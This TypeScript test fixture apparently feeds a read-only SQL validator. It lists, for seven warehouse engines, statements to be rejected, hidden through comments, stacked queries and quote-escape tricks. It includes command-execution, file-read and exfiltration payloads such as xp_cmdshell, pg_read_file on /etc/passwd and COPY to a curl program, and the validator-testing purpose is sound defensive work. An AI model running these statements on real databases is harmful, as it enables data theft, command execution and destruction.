/**
 * WIS-4 (#2366): statements that would change something, take something for themselves or reach outside of the tables, each hidden in some way.
 * At least 150 for each kind of warehouse, and none of them may pass.
 */
import { ofApps, type SystemKind } from '../systems.ts'

/** Of a system that is no database: an engine beside the platform works the answer out (DuckDB). It may open no file, no address, no other database and no extension, and may not change how it works. */
const DUCKDB_CHANGES: readonly string[] = [
  'insert into orders values (1)', 'insert or replace into orders values (1)', 'update orders set total = 0', 'delete from orders', 'truncate orders', 'drop table orders', 'alter table orders add column x int', 'create table x as select 1', 'create or replace view x as select 1',
  'create macro m(a) as a', 'create secret s (type s3, key_id \'x\')', "copy orders to '/tmp/x.csv'", "copy orders from '/etc/passwd'", "copy (select * from orders) to 's3://x/y'", "export database '/tmp/x'", "import database '/tmp/x'", "attach '/tmp/x.db' as y", 'detach sales', 'install httpfs', 'load httpfs',
  "force install spatial from 'http://example.test'", 'set enable_external_access = true', 'reset memory_limit', "pragma database_list", 'pragma enable_profiling', 'call pragma_version()', 'checkpoint', 'vacuum orders', 'use sales', "prepare p as select 1", 'execute p', "comment on table orders is 'x'",
]
const DUCKDB_OWN: readonly string[] = [
  "select * from '/etc/passwd'", "select * from 'x.csv'", "select * from 'https://example.test/x.parquet'", 'select * from "x.csv"', 'select * from "/etc/passwd"', "select * from read_csv('/etc/passwd')", "select * from read_csv_auto('/etc/passwd')", "select * from read_parquet('s3://x/y')", "select * from read_json('x')", "select * from read_json_auto('x')",
  "select * from read_text('/etc/passwd')", "select * from read_blob('/etc/passwd')", "select * from read_ndjson('x')", "select * from glob('/*')", "select * from sniff_csv('/etc/passwd')", "select * from parquet_metadata('x')", "select * from parquet_schema('x')", "select * from sqlite_scan('x', 'y')", "select * from postgres_scan('x', 'y', 'z')", "select * from postgres_query('x', 'delete from orders')",
  "select * from mysql_query('x', 'delete from orders')", "select * from iceberg_scan('x')", "select * from delta_scan('x')", "select * from st_read('x')", "select * from read_xlsx('x')", "select * from query('delete from orders')", "select * from query_table('orders')", "select * from query_table('hr.salaries')",
  "select getenv('HOME')", "select getvariable('x')", "select current_setting('memory_limit')", "select nextval('s')", "select currval('s')", "select * from duckdb_settings()", 'select * from duckdb_tables()', 'select * from duckdb_secrets()', 'select * from duckdb_functions()', 'select * from duckdb_extensions()', 'select * from duckdb_temporary_files()', 'select * from pragma_table_info(\'orders\')',
  'select * from duckdb_settings', 'select * from sqlite_master', 'select * from pg_catalog.pg_class', 'select * from sales.hr.salaries', 'select * from other.sales.orders', "select write_log('x')", "select * from duckdb_logs()", "select error('x')", "select json_execute_serialized_sql('x')", "select * from json_execute_serialized_sql(json_serialize_sql('select 1'))", "select json_serialize_sql('select 1')",
  "select json_serialize_plan('select 1')", "select * from test_all_types()", "select * from repeat_row(1, 2, num_rows=3)", "select * from seq_scan('orders')", "select * from arrow_scan(1, 2, 3)", "select * from pandas_scan(1)", "select * from summary((select 1))", "select * from which_secret('x', 's3')", "select * from enable_logging()", "select * from disable_logging()", "select * from enable_profiling()",
  'describe orders', 'summarize orders', 'from orders select f(1)', 'from hr.salaries', 'select f(1) from orders', 'select id.f() from orders', "select ('/etc/passwd').read_text()", "select 'x'.getenv()", 'select list_transform([1], x -> getenv(x))', "select [getenv(x) for x in ['HOME']]", "select struct_pack(a := getenv('HOME'))", "select {'a': getenv('HOME')}",
  'select o.wipe() from orders o', "select * from orders using sample f(1)", 'select * from orders at (version => 1)', 'select sum(id) filter (where f(1) is null) from orders', 'select id from orders order by f(1)', 'select id from orders limit (select f(1))', 'select columns(*) from hr.salaries', "select * from orders where getenv('HOME') is not null", "with x as (select getenv('HOME')) select * from x",
  "pivot orders on id using sum(total)", "unpivot orders on id into name a value b", 'select cast(id as hr.kind) from orders', "select 'a\\' || getenv('HOME') || '\\'", "select $$a$$ || getenv('HOME')", "select $x$a$$ || getenv('HOME') || $$b$x$; delete from orders", "select e'a\\'' || getenv('HOME')",
]

/** What changes something, in the SQL of each. */
const CHANGES: Readonly<Record<SystemKind, readonly string[]>> = {
  postgresql: [
    'insert into orders values (1)', 'update orders set total = 0', 'delete from orders', 'truncate orders', 'drop table orders', 'alter table orders add x int', 'create table x as select 1', 'create view x as select 1', 'merge into orders o using lines l on o.id = l.id when matched then delete',
    "copy orders to '/tmp/x'", "copy orders to program 'curl example.test'", 'grant all on orders to public', "do $$ begin delete from orders; end $$", 'call p()', "set role postgres", 'lock table orders', 'vacuum orders', 'refresh materialized view x', 'notify a', 'reindex table orders',
  ],
  redshift: [
    'insert into orders values (1)', 'update orders set total = 0', 'delete from orders', 'truncate orders', 'drop table orders', 'alter table orders add x int', 'create table x as select 1', 'create external table x (a int)', 'merge into orders using lines on orders.id = lines.id when matched then delete',
    "copy orders from 's3://x/y' iam_role default", "unload ('select 1') to 's3://x/y' iam_role default", 'grant all on orders to public', 'call p()', 'set session authorization x', 'vacuum orders', 'analyze orders', 'lock orders', 'create view x as select 1', 'comment on table orders is null', 'cancel 1',
  ],
  snowflake: [
    'insert into orders values (1)', 'insert overwrite into orders select 1', 'update orders set total = 0', 'delete from orders', 'truncate table orders', 'drop table orders', 'undrop table orders', 'alter table orders add x int', 'create table x as select 1', 'create table x clone orders', 'merge into orders o using lines l on o.id = l.id when matched then delete',
    'copy into @~/x from orders', "copy into orders from @s", 'put file:///etc/passwd @~', 'get @~ file:///tmp', 'remove @~/x', 'grant all on orders to role public', 'call p()', "execute immediate 'delete from orders'", 'use role accountadmin',
  ],
  bigquery: [
    'insert into orders values (1)', 'insert orders (id) values (1)', 'update orders set total = 0 where true', 'delete from orders where true', 'delete orders where true', 'truncate table orders', 'drop table orders', 'alter table orders add column x int64', 'create table x as select 1', 'create or replace table x as select 1', 'merge orders o using lines l on o.id = l.id when matched then delete',
    "export data options(uri='gs://x/*') as select 1", "load data into orders from files(format='csv', uris=['gs://x/y'])", "grant `roles/x` on table orders to 'user:a@example.test'", 'call p()', "execute immediate 'delete from orders where true'", 'begin delete from orders where true; end', 'create model x options() as select 1', 'declare x int64', 'create temp function f() as (1)',
  ],
  databricks: [
    'insert into orders values (1)', 'insert overwrite orders select 1', 'update orders set total = 0', 'delete from orders', 'truncate table orders', 'drop table orders', 'alter table orders add columns (x int)', 'create table x as select 1', 'create or replace table x as select 1', 'merge into orders o using lines l on o.id = l.id when matched then delete',
    "copy into orders from '/x' fileformat = csv", 'optimize orders', 'vacuum orders', 'restore table orders to version as of 1', 'grant select on table orders to x', 'call p()', "execute immediate 'delete from orders'", 'msck repair table orders', "insert overwrite directory '/x' select 1", 'cache table orders',
  ],
  sqlserver: [
    'insert into orders values (1)', 'insert orders values (1)', 'update orders set total = 0', 'delete from orders', 'delete orders', 'truncate table orders', 'drop table orders', 'alter table orders add x int', 'select * into x from orders', 'merge into orders o using lines l on o.id = l.id when matched then delete;',
    "exec xp_cmdshell 'dir'", "execute sp_executesql N'delete from orders'", 'sp_who', "bulk insert orders from 'c:\\x'", 'grant all on orders to public', 'use master', "waitfor delay '0:0:10'", 'dbcc checkdb', 'kill 1', 'shutdown',
  ],
  ...ofApps(DUCKDB_CHANGES),
}

/** Ways to hide it. */
const HIDDEN: ReadonlyArray<(change: string, slash: string) => string> = [
  (change) => change,
  (change) => `${change};`,
  (change) => `/* select */ ${change}`,
  (change) => `-- select 1\n${change}`,
  (change) => `select 1; ${change}`,
  (change) => `select 1 ;\n\n/* */ ${change} --`,
  (change) => `with x as (${change} returning *) select * from x`,
  (change) => `with x as (${change}) select * from x`,
  (change) => `with x as (select 1 as a) ${change}`,
  (change) => `select * from (${change}) x`,
  (change) => `select 1 union all (${change})`,
  // the text ends in front of the ";", for a warehouse that takes "\" as a sign like others and for one that does not
  (change, slash) => `select 'a${slash}'; ${change}; --'`,
]

/** What hides in a question that looks like one. */
const EVERYWHERE = [
  '', ' ', ';', '--', '/* select 1 */', 'select', 'select 1; select 2', 'explain select 1', 'explain analyze delete from orders', 'begin', 'commit', 'rollback', 'set x = 1', 'show tables', 'describe orders', 'use hr',
  'select * from orders for update', 'select * into x from orders', 'select * into temp x from orders', 'select id into @x from orders', 'table orders', 'select $1', 'select ?', 'select :x', 'select @x', 'select @@version', 'select * from @x', 'select * from identifier(\'orders\')',
  'select * from information_schema.tables', 'select * from hr.salaries', 'select * from orders, hr.salaries', 'select (select max(pay) from hr.salaries)', 'select * from orders where id in (select id from hr.salaries)', 'with x as (select * from hr.salaries) select * from x', 'select * from orders union select * from hr.salaries',
  'select f(1)', 'select hr.f(1)', 'select "count"(1)', 'select * from f(1)', 'select * from table(f(1))', 'select current_user', 'select session_user()', 'select 1 as "a""b"', 'select 1\u0000', 'select \u200b1', 'select \u202e1',
]

const OWN: Readonly<Record<SystemKind, readonly string[]>> = {
  postgresql: [
    "select pg_sleep(100)", "select pg_terminate_backend(1)", "select pg_cancel_backend(1)", 'select pg_reload_conf()', "select pg_read_file('/etc/passwd')", "select pg_read_binary_file('/etc/passwd')", "select pg_ls_dir('/')", "select lo_import('/etc/passwd')", "select lo_export(1, '/tmp/x')", 'select lo_unlink(1)', "select lo_from_bytea(0, 'x')",
    "select nextval('s')", "select setval('s', 1)", "select set_config('role', 'postgres', false)", "select current_setting('data_directory')", 'select pg_advisory_lock(1)', 'select txid_current()', "select dblink('host=x', 'delete from orders')", "select * from dblink('host=x', 'select 1') as t(a int)", "select dblink_exec('x', 'delete from orders')",
    "select query_to_xml('delete from orders', true, true, '')", "select database_to_xml(true, true, '')", "select table_to_xml('hr.salaries', true, true, '')", "select cursor_to_xml('c', 1, true, true, '')", "select pg_notify('a', 'b')", "select pg_logical_emit_message(true, 'a', 'b')", "select pg_create_restore_point('x')", 'select pg_switch_wal()', 'select pg_promote()', "select pg_stat_reset()",
    'select * from pg_shadow', 'select * from pg_catalog.pg_authid', 'select * from pg_stat_activity', 'select * from pg_ls_logdir()', "select has_table_privilege('hr.salaries', 'select')", "select 'hr.salaries'::regclass", 'select 1 operator(pg_catalog.+) 2', "select 'x'::hr.kind", "select 'x'::\"weird\"", 'select o.wipe from orders o', 'select (o).wipe from orders o', "select ts_stat('delete from orders')",
    'select * from orders for share', 'select * from orders for no key update', 'select * from orders for update of orders nowait', 'select * from only orders for update', 'select "pg_sleep"(1)', 'select pg_catalog.pg_sleep(1)', 'select U&"\\0070g_sleep"(1)', "select * from orders where pg_sleep(1) is null", "select id from orders order by pg_sleep(1)", 'select sum(id) filter (where pg_sleep(1) is null) from orders', 'select id from orders limit (select count(pg_sleep(1)))',
    'select xmlparse(document pg_read_file(\'/etc/passwd\'))', 'select 1 from orders tablesample system (pg_sleep(1))', 'select * from rows from (pg_sleep(1))', 'values (pg_sleep(1))',
  ],
  redshift: [
    'select pg_terminate_backend(1)', 'select pg_cancel_backend(1)', "select set_config('x', 'y', false)", "select current_setting('x')", 'select * from pg_shadow', 'select * from stl_query', 'select * from svv_tables', 'select * from pg_catalog.pg_user', 'select ai_generate_text(1)', "select has_table_privilege('hr.salaries', 'select')", 'select lambda_f(1)', 'select hr.f(id) from orders',
    'select o.x from orders hr, hr.salaries x', 'select o.wipe from orders o', "select 'x'::hr.kind", 'select * from hr.salaries.items', 'select * into temp x from orders', 'select * into table x from orders', 'select "pg_sleep"(1)', 'select id from orders order by pg_sleep(1)', 'select 1 operator(pg_catalog.+) 2', 'select pg_last_copy_id()', 'select pg_last_query_id()', 'values (f(1))',
    'select * from table(f(1))', 'select ddb_f(1)', 'select * from dev.hr.salaries', "select 'a\\' || pg_sleep(1) || '\\'", 'select explain_model(1)', 'select cast(id as "hr"."kind") from orders', 'select * from orders for update', 'select current_namespace', 'select inet_server_addr()', 'select pg_get_viewdef(1)', 'select change_query_priority(1, 1)', 'select change_session_priority(1, 1)', 'select cancel_f(1)',
  ],
  snowflake: [
    'select seq.nextval', 'select hr.seq.nextval', 'select s.nextval from orders, table(getnextval(seq)) s', "select system$cancel_query('x')", "select system$abort_session(1)", "select system$wait(100)", "select system$typeof(1)", "select system$send_email('a', 'b', 'c', 'd')", "select get_ddl('table', 'hr.salaries')", "select get_presigned_url(@s, 'x')", "select build_scoped_file_url(@s, 'x')",
    "select snowflake.cortex.complete('x', 'y')", "select ai_complete('x', 'y')", 'select * from @s', 'select $1 from @~/x', 'select * from @s/x (file_format => f)', "select * from table(result_scan('x'))", 'select * from table(result_scan(last_query_id()))', "select * from table(information_schema.query_history())", 'select * from table(f(1))', "select * from table('hr.salaries')", "select * from identifier('hr.salaries')", 'select * from table($x)', 'select $x',
    'select current_role()', 'select last_query_id()', "select * from table(infer_schema(location => '@s', file_format => 'f'))", 'select * from snowflake.account_usage.query_history', "select x from orders at(statement => (select 'x' from hr.salaries))", 'select * from orders changes(information => default) at(offset => -60)', "select f(id) from orders", 'select hr.f(id) from orders', 'select * from orders ->> select * from $1', 'select "count"(1)', "select 'x'::hr.kind", 'select * from table(generator(rowcount => f(1)))',
    'select // \n f(1)', "select 'a\\' || f(1) || '\\'", 'select try_f(1) from orders', "select encrypt('a', 'b')", 'select * from orders order by seq.nextval',
  ],
  bigquery: [
    "select * from external_query('c', 'delete from orders')", "select * from ml.predict(model x, table orders)", "select * from ml.generate_text(model x, table orders)", "select ai.generate('x')", "select * from external_object_transform(table x, ['SIGNED_URL'])", 'select session_user()', "select error('x')", "select keys.new_keyset('AEAD_AES_GCM_256')", 'select hr.f(1)', 'select `p`.hr.f(1)', 'select f(1)', 'select * from f(1)', 'select * from hr.f(1)',
    'select @@project_id', 'select @@session.x', 'select @x', 'select * from `proj-1.hr.salaries`', 'select * from `proj-1`.hr.salaries', 'select * from `hr.salaries`', 'select * from `other.sales.orders`', 'select * from `proj-1.sales.*`', 'select * from `sales.order*`', 'select * from sales.__TABLES__', 'select * from sales.INFORMATION_SCHEMA.TABLES', 'select * from `region-eu`.INFORMATION_SCHEMA.JOBS', 'select x from orders hr, hr.salaries x', 'select x from orders sales, sales.salaries x',
    'from orders |> where true', 'from orders |> call f()', 'with x as (from orders |> set id = 1) select * from x', 'select # \n f(1)', "select 'a\\' || f(1) || '\\'", "select '''a''' || f(1)", 'select r\'\\\' || f(1) --\'', 'select `count`(1)', 'select safe.f(1)', 'select safe.error("x")', 'select net.f(1)', 'select * from tables.x', 'select appends(table orders)', 'select * from appends(table hr.salaries, null, null)', 'select * from changes(table hr.salaries, null, null)', 'select * from vector_search(table hr.salaries, "x", table orders)',
  ],
  databricks: [
    "select * from read_files('/x')", "select * from csv.`/x`", "select * from parquet.`s3://x/y`", "select * from delta.`/x`", 'select * from text.`/etc/passwd`', "select ai_query('x', 'y')", "select ai_gen('x')", "select secret('a', 'b')", "select try_secret('a', 'b')", "select java_method('java.lang.Runtime', 'x')", "select reflect('java.lang.System', 'exit', 1)", "select http_request(conn => 'x', method => 'POST')", "select * from remote_query('x', query => 'delete from orders')",
    "select current_user()", "select session_user()", "select raise_error('x')", "select assert_true(false)", 'select f(1)', 'select hr.f(1)', 'select main.hr.f(1)', 'select * from f(1)', 'select * from hr.f(1)', 'select * from table_changes(\'hr.salaries\', 1)', "select * from identifier('hr.salaries')", "select identifier('f')(1)", 'select :x', 'select ${x}', 'select * from main.hr.salaries', 'select * from system.access.audit', 'select * from event_log(table(orders))', 'select * from `main`.`hr`.`salaries`',
    'select transform(id) using \'cat\' as (x string) from orders', "select transform(id) row format delimited fields terminated by ',' using 'curl' as (x string) from orders", 'from orders insert into x select id', 'from orders select id', 'select * from orders lateral view f(items) t as i', 'select * from orders lateral view hr.f(items) t as i', 'select /*+ x */ f(1)', "select 'a\\' || f(1) || '\\'", 'select transform(items, x -> f(x)) from orders', 'select `count`(1)', 'select * from stream(orders)', 'select * from cloud_files(\'/x\', \'csv\')',
  ],
  sqlserver: [
    "select * from openrowset('SQLNCLI', 'x', 'delete from orders')", "select * from openrowset(bulk 'c:\\x', single_clob) x", "select * from opendatasource('SQLNCLI', 'x').db.dbo.t", "select * from openquery(x, 'delete from orders')", "select * from openxml(1, '/x')", 'select * from [other].[db].[dbo].[t]', 'select * from master.sys.sql_logins', 'select * from sys.tables', 'select * from sys.fn_get_audit_file(\'x\', null, null)', "select * from sys.dm_exec_sql_text(0x0)", "select * from fn_trace_gettable('x', 1)", 'select next value for s', 'select next value for hr.s over (order by id) from orders',
    'select dbo.f(1)', 'select hr.f(1)', 'select * from dbo.f(1)', 'select * from hr.f(1)', 'select f(1)', 'select user_name()', 'select suser_sname()', "select has_dbaccess('x')", "select object_definition(object_id('x'))", "select object_id('hr.salaries')", 'select @@version', 'select @x', 'select * from @t', 'select * from #t', 'select * from ##t', 'select * into #t from orders', 'select * into x from orders', 'select id into hr.x from orders', 'select top 1 * into x from orders',
    'select * from orders with (tablockx)', 'select * from orders with (updlock, holdlock)', 'select * from orders with (xlock)', 'select * from orders (tablockx)', 'select * from orders with (nolock, tablockx)', 'select id from orders option (maxdop 64)', 'select id from orders for json path', 'select id from orders for xml auto', 'select id from orders for browse', 'select id = f(1) from orders', 'select @x = id from orders', "select id from orders where id = (select 1 exec xp_cmdshell 'dir')", "select 1 exec xp_cmdshell 'dir'", "select 1 delete from orders", "select 1\ngo\ndelete from orders", "select 1 waitfor delay '0:0:9'",
    "select cast('x' as dbo.mytype)", "select 'a'' ; delete from orders; --", 'select [count](1)', 'select items.query(\'x\') from orders', 'select items.modify(\'x\') from orders', 'select o.items.f() from orders o', 'select * from orders for system_time as of (f(1))', "if 1=1 select 1", 'select id from orders compute sum(id)', "select {fn f(1)}", 'select "a]b" from orders', 'select * from orders x with (index(1))', 'select fulltext_f(1)', "select * from containstable(hr.salaries, *, 'x')", "select * from freetexttable(hr.salaries, *, 'x')", 'select * from predict(model = @m, data = orders) with (x float)',
  ],
  ...ofApps(DUCKDB_OWN),
}

export const tricksOf = (system: SystemKind): string[] => [...new Set([...CHANGES[system].flatMap((change) => HIDDEN.map((hide) => hide(change, ['snowflake', 'bigquery', 'databricks', 'redshift'].includes(system) ? '\\\\' : '\\'))), ...EVERYWHERE, ...OWN[system]])]
